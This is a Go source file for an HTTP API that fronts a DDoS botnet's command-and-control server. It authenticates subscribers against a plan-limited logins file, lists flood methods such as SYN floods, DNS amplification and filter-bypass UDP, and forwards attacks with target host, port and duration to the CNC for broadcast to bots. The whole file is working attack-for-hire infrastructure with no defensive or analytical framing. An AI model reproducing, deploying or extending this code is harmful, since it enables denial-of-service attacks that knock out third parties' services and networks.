package main

import (
	"bufio"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"
)

// APIResponse defines the standard JSON response structure
type APIResponse struct {
	Status    string      `json:"status"`
	Message   string      `json:"message"`
	Data      interface{} `json:"data,omitempty"`
	Command   string      `json:"command,omitempty"`
	Timestamp string      `json:"timestamp"`
}

// HealthResponse for health check endpoint
type HealthResponse struct {
	Status      string `json:"status"`
	Uptime      string `json:"uptime"`
	BotCount    int    `json:"bot_count"`
	UserCount   int    `json:"user_count"`
	AttackCount int    `json:"active_attacks"`
	Version     string `json:"version"`
	Timestamp   string `json:"timestamp"`
}

// AttackRequest for structured attack requests
type AttackRequest struct {
	User     string `json:"user"`
	Host     string `json:"host"`
	Port     string `json:"port"`
	Duration string `json:"duration"`
	Method   string `json:"method"`
	Threads  string `json:"threads,omitempty"`
}

// UserInfo for user details
type UserInfo struct {
	Username    string `json:"username"`
	MaxBots     int    `json:"max_bots"`
	MaxTime     int    `json:"max_time"`
	Concurrents int    `json:"concurrents"`
	APIAccess   bool   `json:"api_access"`
}

// MethodInfo for available methods
type MethodInfo struct {
	Name        string `json:"name"`
	Description string `json:"description"`
	Layer       int    `json:"layer"`
	Power       string `json:"power"`
}

var (
	startTime    = time.Now()
	apiVersion   = "7.7"
	rateLimiter  = make(map[string]*rateLimitEntry)
	rateMutex    sync.Mutex
	sessionStore = make(map[string]*sessionEntry)
	sessionMutex sync.Mutex
)

type rateLimitEntry struct {
	count     int
	expiresAt time.Time
}

type sessionEntry struct {
	username  string
	expiresAt time.Time
}

const (
	maxRequestsPerMinute = 60
	sessionDuration      = 30 * time.Minute
	cncAddr              = "127.0.0.1:1337"
)

var banner = `
╔════════════════════════════════════════════════════════════════╗
║                                                                ║
║          VIỆT NAM INFRASTRUCTURE - REST API V7.7               ║
║          Hào Khí Dân Tộc - Sức Mạnh Không Giới Hạn             ║
║                                                                ║
║          Version: 7.7 | Premium | Optimized                    ║
║                                                                ║
╚════════════════════════════════════════════════════════════════╝
`

func main() {
	mux := http.NewServeMux()

	// Public endpoints
	mux.HandleFunc("/api/health", corsMiddleware(healthHandler))
	mux.HandleFunc("/api/version", corsMiddleware(versionHandler))
	mux.HandleFunc("/api/methods", corsMiddleware(methodsHandler))

	// Protected endpoints with rate limiting
	mux.HandleFunc("/api/auth", corsMiddleware(rateLimitMiddleware(authHandler)))
	mux.HandleFunc("/api/stats", corsMiddleware(authMiddleware(rateLimitMiddleware(statsHandler))))
	mux.HandleFunc("/api/bots", corsMiddleware(authMiddleware(rateLimitMiddleware(botsHandler))))
	mux.HandleFunc("/api/users", corsMiddleware(authMiddleware(rateLimitMiddleware(usersHandler))))
	mux.HandleFunc("/api/attack", corsMiddleware(authMiddleware(rateLimitMiddleware(attackHandler))))
	mux.HandleFunc("/api/stop", corsMiddleware(authMiddleware(rateLimitMiddleware(stopHandler))))
	mux.HandleFunc("/api/stopall", corsMiddleware(authMiddleware(rateLimitMiddleware(stopAllHandler))))
	mux.HandleFunc("/api/user/info", corsMiddleware(authMiddleware(rateLimitMiddleware(userInfoHandler))))

	fmt.Println(banner)
	fmt.Println("[+] API Server v7.7 khởi động trên :8080...")

	server := &http.Server{
		Addr:         ":8080",
		ReadTimeout:  10 * time.Second,
		WriteTimeout: 15 * time.Second,
		Handler:      mux,
	}

	if err := server.ListenAndServe(); err != nil {
		fmt.Printf("[-] Lỗi Server: %v\n", err)
	}
}

// CORS middleware
func corsMiddleware(next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Access-Control-Allow-Origin", "*")
		w.Header().Set("Access-Control-Allow-Methods", "GET, POST, OPTIONS, DELETE")
		w.Header().Set("Access-Control-Allow-Headers", "Content-Type, Authorization, X-Session-Token")
		w.Header().Set("Access-Control-Max-Age", "86400")

		if r.Method == "OPTIONS" {
			w.WriteHeader(http.StatusOK)
			return
		}
		next(w, r)
	}
}

// Rate limit middleware
func rateLimitMiddleware(next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		ip := getClientIP(r)

		rateMutex.Lock()
		entry, exists := rateLimiter[ip]
		if !exists || time.Now().After(entry.expiresAt) {
			rateLimiter[ip] = &rateLimitEntry{count: 1, expiresAt: time.Now().Add(time.Minute)}
			rateMutex.Unlock()
			next(w, r)
			return
		}
		if entry.count >= maxRequestsPerMinute {
			rateMutex.Unlock()
			sendJSON(w, http.StatusTooManyRequests, APIResponse{
				Status:  "error",
				Message: "Quá nhiều yêu cầu. Vui lòng thử lại sau 1 phút.",
			})
			return
		}
		entry.count++
		rateMutex.Unlock()
		next(w, r)
	}
}

// Auth middleware for session-based authentication
func authMiddleware(next http.HandlerFunc) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		token := r.Header.Get("X-Session-Token")
		if token == "" {
			token = r.URL.Query().Get("token")
		}

		if token == "" {
			// Fallback to basic auth query
			user := r.URL.Query().Get("user")
			pass := r.URL.Query().Get("pass")

			if user != "" && pass != "" && authenticate(user, pass) {
				next(w, r)
				return
			}

			// Fallback to Basic Auth Header
			u, p, ok := r.BasicAuth()
			if ok && authenticate(u, p) {
				next(w, r)
				return
			}

			sendJSON(w, http.StatusUnauthorized, APIResponse{
				Status:  "error",
				Message: "Thiếu thông tin xác thực hoặc không hợp lệ",
			})
			return
		}

		sessionMutex.Lock()
		session, exists := sessionStore[token]
		sessionMutex.Unlock()

		if !exists || time.Now().After(session.expiresAt) {
			sendJSON(w, http.StatusUnauthorized, APIResponse{
				Status:  "error",
				Message: "Session hết hạn hoặc không hợp lệ",
			})
			return
		}

		next(w, r)
	}
}

// Authentication handler
func authHandler(w http.ResponseWriter, r *http.Request) {
	if r.Method != "POST" {
		sendJSON(w, http.StatusMethodNotAllowed, APIResponse{
			Status:  "error",
			Message: "Chỉ hỗ trợ POST",
		})
		return
	}

	user := r.FormValue("user")
	pass := r.FormValue("pass")

	if user == "" || pass == "" {
		sendJSON(w, http.StatusBadRequest, APIResponse{
			Status:  "error",
			Message: "Thiếu username hoặc password",
		})
		return
	}

	if !authenticate(user, pass) {
		sendJSON(w, http.StatusUnauthorized, APIResponse{
			Status:  "error",
			Message: "Thông tin đăng nhập không hợp lệ",
		})
		return
	}

	// Generate session token
	token := generateToken(user)
	sessionMutex.Lock()
	sessionStore[token] = &sessionEntry{
		username:  user,
		expiresAt: time.Now().Add(sessionDuration),
	}
	sessionMutex.Unlock()

	sendJSON(w, http.StatusOK, APIResponse{
		Status:  "success",
		Message: "Xác thực thành công",
		Data: map[string]interface{}{
			"token":      token,
			"expires_in": int(sessionDuration.Seconds()),
			"username":   user,
		},
	})
}

// Health handler
func healthHandler(w http.ResponseWriter, r *http.Request) {
	botCount := 0
	userCount := 0
	attackCount := 0

	// Read bot count from high-performance cache
	data, _ := os.ReadFile("/tmp/bot_count")
	if len(data) > 0 {
		botCount, _ = strconv.Atoi(strings.TrimSpace(string(data)))
	}

	// Calculate real-time user count from logins database
	paths := []string{"logins.txt", "cnc/logins.txt", "../cnc/logins.txt"}
	var file *os.File
	for _, p := range paths {
		f, err := os.Open(p)
		if err == nil {
			file = f
			break
		}
	}

	if file != nil {
		scanner := bufio.NewScanner(file)
		for scanner.Scan() {
			line := scanner.Text()
			if !strings.HasPrefix(line, "#") && strings.TrimSpace(line) != "" {
				userCount++
			}
		}
		file.Close()
	}

	// Poll CNC for precise active attack telemetry
	conn, err := net.DialTimeout("tcp", "127.0.0.1:1337", 1*time.Second)
	if err == nil {
		// Send Zero-Handshake Stats Command
		fmt.Fprintf(conn, "API:STATS\n")

		scanner := bufio.NewScanner(conn)
		for scanner.Scan() {
			line := scanner.Text()
			if strings.HasPrefix(line, "STATS:") {
				numeric_part := ""
				for _, char := range line {
					if char >= '0' && char <= '9' {
						numeric_part += string(char)
					}
				}
				if numeric_part != "" {
					attackCount, _ = strconv.Atoi(numeric_part)
				}
				break // Found it
			}
		}
		conn.Close()
	}

	uptime := time.Since(startTime)

	sendJSON(w, http.StatusOK, HealthResponse{
		Status:      "operational",
		Uptime:      uptime.String(),
		BotCount:    botCount,
		UserCount:   userCount,
		AttackCount: attackCount,
		Version:     apiVersion,
		Timestamp:   time.Now().Format(time.RFC3339),
	})
}

// Version handler
func versionHandler(w http.ResponseWriter, r *http.Request) {
	sendJSON(w, http.StatusOK, APIResponse{
		Status: "success",
		Data: map[string]string{
			"version":   apiVersion,
			"codename":  "VIET-NAM",
			"build":     "2026",
			"api_level": "4",
		},
	})
}

// getUserInfo fetches user limits from the logins database
func getUserInfo(username string) (*UserInfo, error) {
	paths := []string{"logins.txt", "cnc/logins.txt", "../cnc/logins.txt"}
	var file *os.File
	var err error
	for _, p := range paths {
		file, err = os.Open(p)
		if err == nil {
			break
		}
	}
	if file == nil {
		return nil, fmt.Errorf("could not open logins database")
	}
	defer file.Close()

	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := scanner.Text()
		if strings.HasPrefix(line, "#") || strings.TrimSpace(line) == "" {
			continue
		}
		parts := strings.Fields(line)
		if len(parts) < 8 {
			continue
		}

		if parts[0] == username {
			maxBots, _ := strconv.Atoi(parts[2])
			maxTime, _ := strconv.Atoi(parts[3])
			conns, _ := strconv.Atoi(parts[4])
			apiAcc := parts[7] == "1"

			return &UserInfo{
				Username:    username,
				MaxBots:     maxBots,
				MaxTime:     maxTime,
				Concurrents: conns,
				APIAccess:   apiAcc,
			}, nil
		}
	}
	return nil, fmt.Errorf("user not found")
}

// Stats handler
func statsHandler(w http.ResponseWriter, r *http.Request) {
	botCount := 0
	data, _ := os.ReadFile("/tmp/bot_count")
	if len(data) > 0 {
		botCount, _ = strconv.Atoi(strings.TrimSpace(string(data)))
	}

	sendJSON(w, http.StatusOK, APIResponse{
		Status:  "success",
		Message: "Statistics retrieved",
		Data: map[string]interface{}{
			"bots_online": botCount,
			"timestamp":   time.Now().Unix(),
		},
	})
}

// Methods handler - list all available attack methods
func methodsHandler(w http.ResponseWriter, r *http.Request) {
	methods := []MethodInfo{
		{Name: "udpflood", Description: "UDP Classic Flood", Layer: 4, Power: "High"},
		{Name: "synflood", Description: "TCP SYN Packet Flood", Layer: 4, Power: "High"},
		{Name: "ackflood", Description: "TCP ACK Packet Flood", Layer: 4, Power: "High"},
		{Name: "tcpstomp", Description: "TCP STOMP (L4 Elite)", Layer: 4, Power: "Very High"},
		{Name: "udpsmart", Description: "UDP Smart DPI Bypass", Layer: 4, Power: "High"},
		{Name: "tcpsocket", Description: "TCP Socket-based", Layer: 4, Power: "Medium"},
		{Name: "udpbypass", Description: "UDP Bypass (Anti-Filter)", Layer: 4, Power: "Elite"},
		{Name: "tcpbypass", Description: "SYN/TCP Elite Bypass", Layer: 4, Power: "Master"},
		{Name: "synbypass", Description: "Alias for Elite TCP Bypass", Layer: 4, Power: "Master"},
		{Name: "httpflood", Description: "HTTP GET/POST Flood", Layer: 7, Power: "High"},
		{Name: "dnsamp", Description: "DNS Amplification", Layer: 4, Power: "Very High"},
		{Name: "greflood", Description: "GRE Encapsulated Flood", Layer: 4, Power: "High"},
		{Name: "tcpthread", Description: "High-Speed TCP Threads", Layer: 4, Power: "High"},
		{Name: "udpthread", Description: "Threaded UDP Attack", Layer: 4, Power: "High"},
	}

	sendJSON(w, http.StatusOK, APIResponse{
		Status:  "success",
		Message: fmt.Sprintf("%d methods synchronized", len(methods)),
		Data:    methods,
	})
}

// Bots handler
func botsHandler(w http.ResponseWriter, r *http.Request) {
	botCount := 0
	data, _ := os.ReadFile("/tmp/bot_count")
	if len(data) > 0 {
		botCount, _ = strconv.Atoi(strings.TrimSpace(string(data)))
	}

	sendJSON(w, http.StatusOK, APIResponse{
		Status:  "success",
		Message: "Bot statistics",
		Data: map[string]interface{}{
			"total_bots": botCount,
		},
	})
}

// Users handler (admin only)
func usersHandler(w http.ResponseWriter, r *http.Request) {
	sendJSON(w, http.StatusOK, APIResponse{
		Status:  "success",
		Message: "Users list restricted",
		Data:    []UserInfo{},
	})
}

// Attack handler
func attackHandler(w http.ResponseWriter, r *http.Request) {
	var host, port, duration, method string
	var username string

	// Support both GET and POST
	if r.Method == "POST" {
		var req AttackRequest
		if err := json.NewDecoder(r.Body).Decode(&req); err == nil {
			host = req.Host
			port = req.Port
			duration = req.Duration
			method = req.Method
			username = req.User
		}
	}

	// Fallback to query params
	if host == "" {
		host = r.URL.Query().Get("host")
		port = r.URL.Query().Get("port")
		duration = r.URL.Query().Get("duration")
		method = r.URL.Query().Get("method")
		username = r.URL.Query().Get("user")
	}

	if host == "" || port == "" || duration == "" || method == "" {
		sendJSON(w, http.StatusBadRequest, APIResponse{
			Status:  "error",
			Message: "Thiếu tham số bắt buộc (host, port, duration, method)",
		})
		return
	}

	// Fetch user info for validation
	uInfo, err := getUserInfo(username)
	if err != nil {
		sendJSON(w, http.StatusUnauthorized, APIResponse{Status: "error", Message: "User verify failed"})
		return
	}

	// Validate duration against plan
	dur, _ := strconv.Atoi(duration)
	if dur <= 0 || dur > uInfo.MaxTime {
		sendJSON(w, http.StatusBadRequest, APIResponse{
			Status:  "error",
			Message: fmt.Sprintf("Thời gian không hợp lệ (Giới hạn tài khoản: %d giây)", uInfo.MaxTime),
		})
		return
	}

	// Construct Zero-Handshake Command
	api_cmd := fmt.Sprintf("API:CMD:.%s %s %s dport=%s", method, host, duration, port)

	conn, err := net.DialTimeout("tcp", "127.0.0.1:1337", 5*time.Second)
	if err != nil {
		http.Error(w, "Failed to connect to CNC", http.StatusInternalServerError)
		return
	}
	defer conn.Close()

	// Send Zero-Handshake Mission
	fmt.Fprintf(conn, "%s\n", api_cmd)

	logAttack(r, method, host, port, duration)

	sendJSON(w, http.StatusOK, APIResponse{
		Status:  "success",
		Message: "Attack broadcasted successful",
		Command: api_cmd,
		Data: map[string]interface{}{
			"target": host, "port": port, "duration": duration, "method": method,
		},
	})
}

// Stop handler
func stopHandler(w http.ResponseWriter, r *http.Request) {
	target := r.URL.Query().Get("target")
	if target == "" {
		sendJSON(w, http.StatusBadRequest, APIResponse{Status: "error", Message: "Target required"})
		return
	}

	conn, err := net.DialTimeout("tcp", "127.0.0.1:1337", 5*time.Second)
	if err != nil {
		sendJSON(w, http.StatusInternalServerError, APIResponse{Status: "error", Message: "CNC Handover Failed"})
		return
	}
	defer conn.Close()

	// Send Zero-Handshake Stop
	fmt.Fprintf(conn, "API:STOP:%s\n", target)

	sendJSON(w, http.StatusOK, APIResponse{Status: "success", Message: "Stop signal sent for " + target})
}

// Stop all handler
func stopAllHandler(w http.ResponseWriter, r *http.Request) {
	conn, err := net.DialTimeout("tcp", "127.0.0.1:1337", 5*time.Second)
	if err != nil {
		sendJSON(w, http.StatusInternalServerError, APIResponse{Status: "error", Message: "CNC Handover Failed"})
		return
	}
	defer conn.Close()

	// Send Zero-Handshake Stop All
	fmt.Fprintf(conn, "API:STOPALL\n")

	sendJSON(w, http.StatusOK, APIResponse{Status: "success", Message: "Emergency stop sent to all bots"})
}

// User info handler
func userInfoHandler(w http.ResponseWriter, r *http.Request) {
	username := r.URL.Query().Get("user")
	info, err := getUserInfo(username)
	if err != nil {
		sendJSON(w, http.StatusNotFound, APIResponse{Status: "error", Message: "User not found"})
		return
	}

	sendJSON(w, http.StatusOK, APIResponse{Status: "success", Data: info})
}

// Helper functions
func sendJSON(w http.ResponseWriter, status int, response interface{}) {
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.WriteHeader(status)
	json.NewEncoder(w).Encode(response)
}

func authenticate(username, password string) bool {
	if username == "" || password == "" {
		return false
	}

	paths := []string{"logins.txt", "cnc/logins.txt", "../cnc/logins.txt"}
	var file *os.File
	var err error
	for _, p := range paths {
		file, err = os.Open(p)
		if err == nil {
			break
		}
	}

	if file == nil {
		return false
	}
	defer file.Close()

	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := scanner.Text()
		if strings.HasPrefix(line, "#") || strings.TrimSpace(line) == "" {
			continue
		}
		parts := strings.Fields(line)
		if len(parts) < 8 {
			continue
		}

		if parts[0] == username && parts[1] == password && parts[7] == "1" {
			return true
		}
	}
	return false
}

func generateToken(username string) string {
	data := username + time.Now().String() + "vietnam"
	hash := sha256.Sum256([]byte(data))
	return hex.EncodeToString(hash[:])
}

func getClientIP(r *http.Request) string {
	ip := r.Header.Get("X-Forwarded-For")
	if ip == "" {
		ip = r.Header.Get("X-Real-IP")
	}
	if ip == "" {
		ip = r.RemoteAddr
	}
	// Remove port if present
	if strings.Contains(ip, ":") {
		ip = strings.Split(ip, ":")[0]
	}
	return ip
}

func logAttack(r *http.Request, method, host, port, duration string) {
	ip := getClientIP(r)
	timestamp := time.Now().Format("2006-01-02 15:04:05")

	// Check log file size and rotate if needed (>1MB)
	if fi, err := os.Stat("api_attacks.log"); err == nil && fi.Size() > 1048576 {
		os.Rename("api_attacks.log", "api_attacks.log.old")
	}

	// Simple file logging
	f, err := os.OpenFile("api_attacks.log", os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	fmt.Fprintf(f, "[%s] IP:%s Method:%s Target:%s Port:%s Duration:%ss\n",
		timestamp, ip, method, host, port, duration)
}
